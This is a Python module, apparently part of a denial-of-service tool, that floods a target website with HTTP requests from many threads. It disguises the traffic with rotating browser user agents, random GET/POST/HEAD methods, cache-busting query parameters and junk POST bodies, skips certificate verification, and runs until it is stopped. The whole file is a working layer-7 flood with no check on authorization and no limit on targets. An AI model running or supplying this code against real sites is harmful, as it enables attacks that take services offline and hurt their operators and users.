import random
import ssl
import threading
import urllib.parse

from utils.stats import Stats

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 13_6) AppleWebKit/605.1.15 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) Gecko/20100101 Firefox/126.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148",
    "Mozilla/5.0 (Linux; Android 14) AppleWebKit/537.36 Chrome/125.0 Mobile Safari/537.36",
]

METHODS = ["GET", "POST", "HEAD"]


def _parse_target(url):
    if "://" not in url:
        url = "http://" + url
    p = urllib.parse.urlsplit(url)
    host = p.hostname
    port = p.port or (443 if p.scheme == "https" else 80)
    path = p.path or "/"
    if p.query:
        path += "?" + p.query
    return p.scheme, host, port, path


def _worker(scheme, host, port, path, duration, stats, stop_event):
    import socket
    import time
    end = time.time() + duration if duration else None
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE

    while not stop_event.is_set():
        try:
            raw = socket.create_connection((host, port), timeout=4)
            if scheme == "https":
                raw = ctx.wrap_socket(raw, server_hostname=host)

            method = random.choice(METHODS)
            ua = random.choice(USER_AGENTS)
            cache_buster = random.randint(0, 999999)
            req_path = f"{path}{'&' if '?' in path else '?'}_={cache_buster}"

            body = ""
            headers = [
                f"{method} {req_path} HTTP/1.1",
                f"Host: {host}",
                f"User-Agent: {ua}",
                "Accept: */*",
                "Connection: close",
                "Cache-Control: no-cache",
            ]
            if method == "POST":
                body = "x=" + "a" * random.randint(50, 400)
                headers.append("Content-Type: application/x-www-form-urlencoded")
                headers.append(f"Content-Length: {len(body)}")

            request = "\r\n".join(headers) + "\r\n\r\n" + body
            data = request.encode()
            raw.sendall(data)
            raw.recv(2048)
            raw.close()
            stats.add(1, len(data))
        except Exception:
            stats.error()
        if end and time.time() >= end:
            stop_event.set()
            break


def launch(url, threads, duration=None, label="HTTP"):
    scheme, host, port, path = _parse_target(url)
    stop_event = threading.Event()
    stats = Stats(label)
    stats.start()

    workers = [
        threading.Thread(
            target=_worker,
            args=(scheme, host, port, path, duration, stats, stop_event),
            daemon=True,
        )
        for _ in range(threads)
    ]
    for w in workers:
        w.start()

    try:
        if duration:
            stop_event.wait(duration)
        else:
            import time
            while True:
                time.sleep(1)
    except KeyboardInterrupt:
        stop_event.set()
    finally:
        stop_event.set()
        for w in workers:
            w.join(timeout=3)
        stats.stop()
        stats.summary()
